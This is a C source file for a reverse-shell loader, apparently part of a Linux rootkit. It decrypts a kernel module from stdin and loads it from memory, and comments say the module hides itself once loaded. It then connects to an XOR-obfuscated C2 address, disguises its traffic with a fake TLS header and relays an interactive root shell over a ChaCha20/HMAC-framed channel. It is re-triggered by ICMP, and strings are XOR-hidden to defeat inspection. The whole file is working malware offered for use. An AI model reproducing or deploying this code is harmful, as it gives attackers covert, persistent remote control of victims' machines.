/* loader.c — single-purpose revshell loader (revshell-only design).
 *
 * Flow (linear, no modes):
 *   1. read blob from stdin: [32B key][12B nonce][chacha20 .ko]
 *   2. decrypt → memfd → finit_module (module self-hides on init)
 *   3. connect C2, send a TLS-shaped record header, then a two-nonce
 *      handshake; all further traffic is ChaCha20 framed (see below)
 *   4. openpty() (TIOCGPTPEER — no /dev/pts path in trace)
 *   5. fork → child: setsid + TIOCSCTTY + dup2 →
 *      execve("<shell>", {"--noprofile","--norc","-i"}, env)
 *   6. parent: poll() relay socket ↔ pty master, encrypt/decrypt frames
 *   7. shell exit → clean shutdown — next ICMP packet re-triggers
 *
 * Wire format after the fake TLS header (29 bytes):
 *   C→S: 16-byte client nonce
 *   S→C: 16-byte server nonce
 *   key  = ChaCha20(secret, nonce=client_nonce[0..12], ctr=1) over
 *          (client_nonce || server_nonce)            [32 bytes]
 *   frame: u32 be length | u32 be counter | ciphertext | 16-byte tag
 *          ciphertext = ChaCha20(key, nonce=[dir,ctr,0…], ctr=0)
 *          tag = HMAC-SHA256(key, dir||ctr||ciphertext)[:16]
 *   dir: 0 = client→server, 1 = server→client; counter strictly ++.
 *   Confirmation: encrypted "NCH1" from the client, "NCH2" from the server.
 *
 * All identifying literals (env, argv, shell paths, prctl name, session
 * secret) are XOR-decoded at runtime so `strings` shows nothing useful.
 *
 * Build: gcc -Os -o loader loader.c chacha20.c -lutil && strip loader
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <poll.h>
#include <termios.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include "hmac_sha256.h"
#include <sys/wait.h>
#include <sys/syscall.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pty.h>
#include <sys/prctl.h>
#include <sys/stat.h>

#ifndef __NR_finit_module
#define __NR_finit_module 313
#endif
#ifndef __NR_memfd_create
#define __NR_memfd_create 319
#endif
#ifndef notrace
# define notrace __attribute__((noinline))
#endif

/* F5: C2 IP is XOR-encoded by the Makefile; decoded at runtime only. */
#ifndef NCH_C2_XOR
# define NCH_C2_XOR 42
#endif
#ifndef NCH_C2_IP_ENC
# define NCH_C2_IP_ENC {27,24,29,4,26,4,26,4,27,0}
#endif
#ifndef NCH_C2_IP_LEN
# define NCH_C2_IP_LEN 0
#endif
#ifndef C2_PORT
# define C2_PORT 443
#endif
/* Session secret: XOR-encoded 32-byte TRIGGER_SECRET (build-time). */
#ifndef NCH_SESS_KEY_ENC
# define NCH_SESS_KEY_ENC {0}
#endif
#ifndef NCH_SESS_KEY_LEN
# define NCH_SESS_KEY_LEN 32
#endif

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

#define XK 0x5A

/* @ENV@ */
static const unsigned char _enc_env[] = {0x12,0x13,0x09,0x0e,0x1c,0x13,0x16,0x1f,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x12,0x13,0x09,0x0e,0x09,0x13,0x00,0x1f,0x67,0x6a,0x5a,0x12,0x13,0x09,0x0e,0x1c,0x13,0x16,0x1f,0x09,0x13,0x00,0x1f,0x67,0x6a,0x5a,0x12,0x13,0x09,0x0e,0x19,0x15,0x14,0x0e,0x08,0x15,0x16,0x67,0x33,0x3d,0x34,0x35,0x28,0x3f,0x38,0x35,0x2e,0x32,0x60,0x3f,0x28,0x3b,0x29,0x3f,0x3e,0x2f,0x2a,0x29,0x5a,0x12,0x13,0x09,0x0e,0x13,0x1d,0x14,0x15,0x08,0x1f,0x67,0x70,0x5a,0x09,0x1b,0x0c,0x1f,0x12,0x13,0x09,0x0e,0x67,0x6a,0x5a,0x12,0x13,0x09,0x0e,0x16,0x15,0x1d,0x67,0x5a,0x12,0x13,0x09,0x0e,0x15,0x08,0x03,0x67,0x5a,0x0a,0x08,0x15,0x17,0x0a,0x0e,0x05,0x19,0x15,0x17,0x17,0x1b,0x14,0x1e,0x67,0x5a,0x13,0x14,0x0a,0x0f,0x0e,0x08,0x19,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x0a,0x03,0x0e,0x12,0x15,0x14,0x09,0x0e,0x1b,0x08,0x0e,0x0f,0x0a,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x0a,0x03,0x0e,0x12,0x15,0x14,0x05,0x12,0x13,0x09,0x0e,0x15,0x08,0x03,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x1d,0x1e,0x18,0x12,0x13,0x09,0x0e,0x1c,0x13,0x16,0x1f,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x16,0x1f,0x09,0x09,0x12,0x13,0x09,0x0e,0x1c,0x13,0x16,0x1f,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a,0x0e,0x1f,0x08,0x17,0x67,0x3e,0x2f,0x37,0x38,0x5a,0x12,0x15,0x17,0x1f,0x67,0x75,0x28,0x35,0x35,0x2e,0x5a,0x0a,0x1b,0x0e,0x12,0x67,0x75,0x2f,0x29,0x28,0x75,0x36,0x35,0x39,0x3b,0x36,0x75,0x29,0x38,0x33,0x34,0x60,0x75,0x2f,0x29,0x28,0x75,0x36,0x35,0x39,0x3b,0x36,0x75,0x38,0x33,0x34,0x60,0x75,0x2f,0x29,0x28,0x75,0x29,0x38,0x33,0x34,0x60,0x75,0x2f,0x29,0x28,0x75,0x38,0x33,0x34,0x60,0x75,0x29,0x38,0x33,0x34,0x60,0x75,0x38,0x33,0x34,0x5a,0x0a,0x09,0x6b,0x67,0x79,0x7a,0x5a,0x18,0x1b,0x09,0x12,0x05,0x1f,0x14,0x0c,0x67,0x75,0x3e,0x3f,0x2c,0x75,0x34,0x2f,0x36,0x36,0x5a};
/* @ARGV@ */
static const unsigned char _enc_argv[] = {0x38,0x3b,0x29,0x32,0x5a,0x77,0x77,0x34,0x35,0x2a,0x28,0x35,0x3c,0x33,0x36,0x3f,0x5a,0x77,0x77,0x34,0x35,0x28,0x39,0x5a,0x77,0x33,0x5a};
static const unsigned char _enc_argvsh[] = {0x29,0x32,0x5a,0x77,0x33,0x5a};
static const unsigned char _enc_bash[] = {0x75,0x38,0x33,0x34,0x75,0x38,0x3b,0x29,0x32,0x5a};
static const unsigned char _enc_bash_usr[] = {0x75,0x2f,0x28,0x75,0x38,0x33,0x34,0x75,0x38,0x3b,0x29,0x32,0x5a};
static const unsigned char _enc_sh[] = {0x75,0x38,0x33,0x34,0x75,0x29,0x32,0x5a};
static const unsigned char _enc_proc[] = {0x01,0x31,0x2d,0x35,0x28,0x31,0x3f,0x28,0x75,0x6a,0x60,0x6b,0x07,0x5a};
static const unsigned char _enc_sess[] = NCH_SESS_KEY_ENC;

static char ld_env[424];
static char ld_argv[64];
static char ld_argvsh[16];
static char ld_bash[16];
static char ld_bash_usr[24];
static char ld_sh[16];
static char ld_proc[16];
static uint8_t ld_sess[32];
static char c2_host_buf[64];

static notrace void xdec(void *dst, const unsigned char *enc, size_t n)
{
    size_t i;
    char *d = dst;
    for (i = 0; i < n; i++)
        d[i] = (char)(enc[i] ^ XK);
}

static notrace void decode_pool(void)
{
    xdec(ld_env, _enc_env, sizeof(_enc_env));
    xdec(ld_argv, _enc_argv, sizeof(_enc_argv));
    xdec(ld_argvsh, _enc_argvsh, sizeof(_enc_argvsh));
    xdec(ld_bash, _enc_bash, sizeof(_enc_bash));
    xdec(ld_bash_usr, _enc_bash_usr, sizeof(_enc_bash_usr));
    xdec(ld_sh, _enc_sh, sizeof(_enc_sh));
    xdec(ld_proc, _enc_proc, sizeof(_enc_proc));
    xdec(ld_sess, _enc_sess, NCH_SESS_KEY_LEN < 32 ? NCH_SESS_KEY_LEN : 32);

    /* C2 IP decoded at runtime — not a string in the binary */
    {
        static const unsigned char enc[] = NCH_C2_IP_ENC;
        int i;
#if NCH_C2_IP_LEN > 0
        for (i = 0; i < NCH_C2_IP_LEN && i < 63; i++)
#else
        for (i = 0; enc[i] && i < 63; i++)
#endif
            c2_host_buf[i] = (char)(enc[i] ^ NCH_C2_XOR);
        c2_host_buf[i] = '\0';
    }
}

/* Split a NUL-separated block into an argv-style pointer array. */
static notrace char **split_args(char *blob, char **vec, int cap)
{
    int i = 0;
    char *p = blob;
    while (*p && i < cap - 1) {
        vec[i++] = p;
        p += strlen(p) + 1;
    }
    vec[i] = NULL;
    return vec;
}

static ssize_t read_all_fd(int fd, uint8_t *buf, size_t len)
{
    size_t off = 0;
    while (off < len) {
        ssize_t r = read(fd, buf + off, len - off);
        if (r > 0) {
            off += (size_t)r;
            continue;
        }
        if (r == 0)
            return -1;      /* peer closed mid-frame */
        if (errno == EINTR)
            continue;
        return -1;
    }
    return (ssize_t)off;
}

static int write_all_fd(int fd, const void *buf, size_t len)
{
    const uint8_t *p = buf;
    size_t off = 0;
    while (off < len) {
        ssize_t w = write(fd, p + off, len - off);
        if (w <= 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        off += (size_t)w;
    }
    return 0;
}

static uint8_t *read_stdin_all(size_t *n)
{
    size_t cap = 1 << 20, len = 0;
    uint8_t *buf = malloc(cap);
    ssize_t r;
    struct stat st;
    if (!buf) return NULL;
    /* UMH-spawned instances inherit the spawning kworker's stdin: on 4.4
     * that is an open pipe that never reaches EOF, and a plain read(0)
     * would block forever before the C2 connect (observed: no 8443
     * connection, loader stuck before main()). Treat any non-regular
     * stdin as "no blob provided" — the module is already loaded in that
     * spawn path, so empty-blob is the correct semantic. */
    if (fstat(0, &st) == 0 && !S_ISREG(st.st_mode)) {
        *n = 0;
        return buf;
    }
    for (;;) {
        r = read(0, buf + len, cap - len);
        if (r > 0) {
            len += (size_t)r;
            if (len == cap) {
                cap *= 2;
                uint8_t *nb = realloc(buf, cap);
                if (!nb) { free(buf); return NULL; }
                buf = nb;
            }
            continue;
        }
        if (r == 0)
            break;              /* clean EOF */
        if (errno == EINTR)
            continue;           /* retry: a short read would truncate the blob */
        fprintf(stderr, "stdin read: %s\n", strerror(errno));
        free(buf);
        return NULL;            /* real error: never pass a truncated blob on */
    }
    *n = len;
    return buf;
}

/* ---------------- session framing ---------------- */
static uint8_t s_key[32];
static uint32_t s_tx, s_rx;

static notrace void frame_nonce(uint8_t n[12], uint8_t dir, uint32_t ctr)
{
    memset(n, 0, 12);
    n[0] = dir;
    n[1] = (uint8_t)(ctr >> 24);
    n[2] = (uint8_t)(ctr >> 16);
    n[3] = (uint8_t)(ctr >> 8);
    n[4] = (uint8_t)ctr;
}

/* 16-byte HMAC-SHA256 over dir || ctr || len || ciphertext, keyed with the
 * 32-byte session key. Unlike a keyed checksum, an on-path observer cannot
 * forge it for a modified ciphertext without the key. */
static notrace void sess_tag(uint8_t out[16], uint8_t dir, uint32_t ctr,
                             const uint8_t *ct, size_t n)
{
    struct hmac_ctx h;
    uint8_t hdr[9], mac[32];

    hdr[0] = dir;
    hdr[1] = (uint8_t)(ctr >> 24);
    hdr[2] = (uint8_t)(ctr >> 16);
    hdr[3] = (uint8_t)(ctr >> 8);
    hdr[4] = (uint8_t)ctr;
    hdr[5] = (uint8_t)(n >> 24);
    hdr[6] = (uint8_t)(n >> 16);
    hdr[7] = (uint8_t)(n >> 8);
    hdr[8] = (uint8_t)n;
    nch_hmac_init(&h, s_key, 32);
    nch_hmac_update(&h, hdr, sizeof(hdr));
    nch_hmac_update(&h, ct, n);
    nch_hmac_final(&h, mac);
    memcpy(out, mac, 16);
}

static notrace int tag_eq(const uint8_t *a, const uint8_t *b, size_t n)
{
    uint8_t d = 0;
    size_t i;

    for (i = 0; i < n; i++)
        d |= (uint8_t)(a[i] ^ b[i]);
    return d == 0;
}

static notrace void sess_set_timeouts(int fd, int sec)
{
    struct timeval tv;
    int one = 1, idle = 10, intvl = 5, cnt = 3;

    tv.tv_sec = sec;
    tv.tv_usec = 0;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    /* The relay loop blocks in poll(-1); a peer that vanishes without
     * FIN/RST would otherwise keep it there forever. Keepalive makes
     * poll return with ETIMEDOUT. */
    setsockopt(fd, SOL_SOCKET, SO_KEEPALIVE, &one, sizeof(one));
#ifdef TCP_KEEPIDLE
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPIDLE, &idle, sizeof(idle));
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPINTVL, &intvl, sizeof(intvl));
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPCNT, &cnt, sizeof(cnt));
#endif
}

static notrace int sess_send(int fd, const uint8_t *data, size_t n)
{
    uint8_t out[8 + 4096 + 16];
    uint8_t nc[12];
    uint32_t be;

    if (n > 4096)
        n = 4096;
    be = htonl((uint32_t)n);
    memcpy(out, &be, 4);
    be = htonl(s_tx);
    memcpy(out + 4, &be, 4);
    memcpy(out + 8, data, n);
    frame_nonce(nc, 0, s_tx);
    chacha20_xor(out + 8, n, s_key, nc, 0);
    sess_tag(out + 8 + n, 0, s_tx, out + 8, n);
    s_tx++;
    return write_all_fd(fd, out, n + 8 + 16);
}

static notrace int sess_recv(int fd, uint8_t *data, size_t cap, size_t *got)
{
    uint8_t hdr[8], tag[16], want[16];
    uint8_t nc[12];
    uint32_t len, ctr;

    if (read_all_fd(fd, hdr, 8) < 0)
        return -1;
    memcpy(&len, hdr, 4);
    memcpy(&ctr, hdr + 4, 4);
    len = ntohl(len);
    ctr = ntohl(ctr);
    if (len > cap || ctr != s_rx)
        return -1;
    if (read_all_fd(fd, data, len) < 0)
        return -1;
    if (read_all_fd(fd, tag, 16) < 0)
        return -1;
    sess_tag(want, 1, ctr, data, len);
    if (!tag_eq(tag, want, 16))
        return -1;              /* wrong key or tampered frame */
    frame_nonce(nc, 1, ctr);
    chacha20_xor(data, len, s_key, nc, 0);
    s_rx++;
    *got = len;
    return 0;
}

static notrace int sess_handshake(int fd)
{
    uint8_t cn[16], sn[16], buf[32], nc[12];

    {
        int f = open("/dev/urandom", O_RDONLY);
        if (f >= 0) {
            if (read_all_fd(f, cn, 16) != 16)
                memset(cn, 0x33, sizeof(cn));
            close(f);
        } else {
            memset(cn, 0x33, sizeof(cn));
        }
    }
    if (write_all_fd(fd, cn, 16) < 0)
        return -1;
    if (read_all_fd(fd, sn, 16) < 0)
        return -1;

    memcpy(buf, cn, 16);
    memcpy(buf + 16, sn, 16);
    memcpy(nc, cn, 12);
    chacha20_xor(buf, 32, ld_sess, nc, 1);
    memcpy(s_key, buf, 32);

    /* Key confirmation: both sides prove they derived the same key before
     * any operator command is decrypted into the PTY. A wrong secret makes
     * these frames fail the tag check. */
    s_tx = s_rx = 0;
    if (sess_send(fd, (const uint8_t *)"NCH1", 4) < 0)
        return -1;
    {
        size_t got = 0;
        uint8_t reply[8];
        if (sess_recv(fd, reply, sizeof(reply), &got) < 0 ||
            got != 4 || memcmp(reply, "NCH2", 4) != 0)
            return -1;
    }
    return 0;
}

int main(void)
{
    size_t blob_len = 0;
    uint8_t *blob;
    int sock, master, slave, pid;

    decode_pool();
    prctl(PR_SET_NAME, ld_proc, 0, 0, 0);

    blob = read_stdin_all(&blob_len);

    if (blob && blob_len >= 44) {
        uint8_t *key = blob, *nonce = blob + 32, *ct = blob + 44;
        size_t ko_len = blob_len - 44;

        chacha20_xor(ct, ko_len, key, nonce, 1);

        int mfd = (int)syscall(__NR_memfd_create, "kd", 0);
        if (mfd < 0) _exit(1);
        if (write_all_fd(mfd, ct, ko_len) < 0) _exit(1);
        lseek(mfd, 0, SEEK_SET);
        free(blob);

        long rc = syscall(__NR_finit_module, mfd, "", 0);
        close(mfd);
        if (rc < 0 && errno != EEXIST)
            _exit(1);
    } else if (blob_len != 0) {
        /* A 1..43-byte blob is a truncated stream: finit_module would be
         * skipped and the caller would still record "module loaded". An
         * EMPTY stdin is legitimate — the module is already loaded (insmod /
         * initrd) and the loader only has to serve the shell. */
        free(blob);
        fprintf(stderr, "blob truncated (%zu bytes, need >= 44 or empty)\n",
                blob_len);
        _exit(1);
    } else {
        free(blob);
    }

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) _exit(1);
    {
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET;
        /* Port env var name decoded at runtime — not a string literal. */
        {
            static const unsigned char _penv_enc[] = {
                0x14,0x19,0x32,0x05,0x19,0x68,0x05,0x0a,0x35,0x28,0x2e,0x00
            };
            char penv_name[16] = {0};
            int _pi;
            for (_pi = 0; _penv_enc[_pi]; _pi++)
                penv_name[_pi] = (char)(_penv_enc[_pi] ^ XK);
            const char *port_env = getenv(penv_name);
            int runtime_port = (port_env && *port_env) ? atoi(port_env) : 0;
            sa.sin_port = htons((runtime_port > 0 && runtime_port < 65536)
                                ? (unsigned short)runtime_port
                                : C2_PORT);
        }
        if (inet_pton(AF_INET, c2_host_buf, &sa.sin_addr) != 1)
            _exit(1);
        /* Non-blocking connect with a 10s cap: a filtered C2 IP must not
         * leave a hidden loader for the kernel's SYN-retry window (~2min). */
        fcntl(sock, F_SETFL, fcntl(sock, F_GETFL, 0) | O_NONBLOCK);
        if (connect(sock, (struct sockaddr *)&sa, sizeof(sa)) < 0 &&
            errno != EINPROGRESS)
            _exit(1);
        {
            struct pollfd pfd;
            int soerr = 0;
            socklen_t sl = sizeof(soerr);
            pfd.fd = sock;
            pfd.events = POLLOUT;
            pfd.revents = 0;
            if (poll(&pfd, 1, 10000) <= 0 ||
                getsockopt(sock, SOL_SOCKET, SO_ERROR, &soerr, &sl) < 0 ||
                soerr)
                _exit(1);   /* module stays armed; next ICMP re-triggers us */
        }
        fcntl(sock, F_SETFL, fcntl(sock, F_GETFL, 0) & ~O_NONBLOCK);
        sess_set_timeouts(sock, 15);
    }

    /* Traffic blending: first bytes look like a TLS 1.2 record. */
    {
        uint8_t hello[5 + 24];
        memset(hello + 5, 0, 24);   /* defined bytes if urandom is unavailable */
        hello[0] = 0x16;
        hello[1] = 0x03; hello[2] = 0x01;
        hello[3] = 0x00; hello[4] = 24;
        int f = open("/dev/urandom", O_RDONLY);
        if (f >= 0) {
            (void)read_all_fd(f, hello + 5, 24);
            close(f);
        }
        if (write_all_fd(sock, hello, sizeof(hello)) < 0)
            _exit(1);
    }

    if (sess_handshake(sock) < 0)
        _exit(1);

    if (openpty(&master, &slave, NULL, NULL, NULL) < 0) {
        close(sock);
        _exit(1);
    }

    pid = fork();
    if (pid < 0) { close(sock); close(master); close(slave); _exit(1); }

    if (pid == 0) {
        char **envp;
        char *argv[6];
        static char *vec[24];

        close(master);
        close(sock);
        setsid();
        ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0); dup2(slave, 1); dup2(slave, 2);
        if (slave > 2) close(slave);

        chdir("/");
        envp = split_args(ld_env, vec, 24);
        split_args(ld_argv, argv, 6);
        execve(ld_bash, argv, envp);
        /* Some minimal images have bash only in /usr/bin. */
        execve(ld_bash_usr, argv, envp);
        /* Fallback: try sh if bash is unavailable */
        {
            char **envp2;
            char *avsh[3];
            static char *vec2[8];
            envp2 = split_args(ld_env, vec2, 8);
            split_args(ld_argvsh, avsh, 3);
            execve(ld_sh, avsh, envp2);
        }
        _exit(127);
    }
    close(slave);

    /* relay socket ↔ pty master, framed/encrypted */
    {
        struct pollfd pf[2];
        uint8_t iobuf[4096];
        int running = 1;
        size_t got;

        pf[0].fd = sock;    pf[0].events = POLLIN;
        pf[1].fd = master;  pf[1].events = POLLIN;

        while (running) {
            pf[0].revents = pf[1].revents = 0;
            if (poll(pf, 2, -1) < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (pf[0].revents & (POLLIN | POLLHUP)) {
                if (sess_recv(sock, iobuf, sizeof(iobuf), &got) < 0)
                    break;
                if (got && write_all_fd(master, iobuf, got) < 0)
                    break;
            }
            if (pf[1].revents & (POLLIN | POLLHUP)) {
                ssize_t r = read(master, iobuf, sizeof(iobuf));
                if (r <= 0) break;
                if (sess_send(sock, iobuf, (size_t)r) < 0) break;
            }
            if (pf[0].revents & POLLERR) break;
            if (pf[1].revents & POLLERR) break;
        }
    }

    close(master);
    close(sock);
    kill(pid, SIGKILL);
    {
        int status;
        waitpid(pid, &status, 0);
    }
    return 0;
}
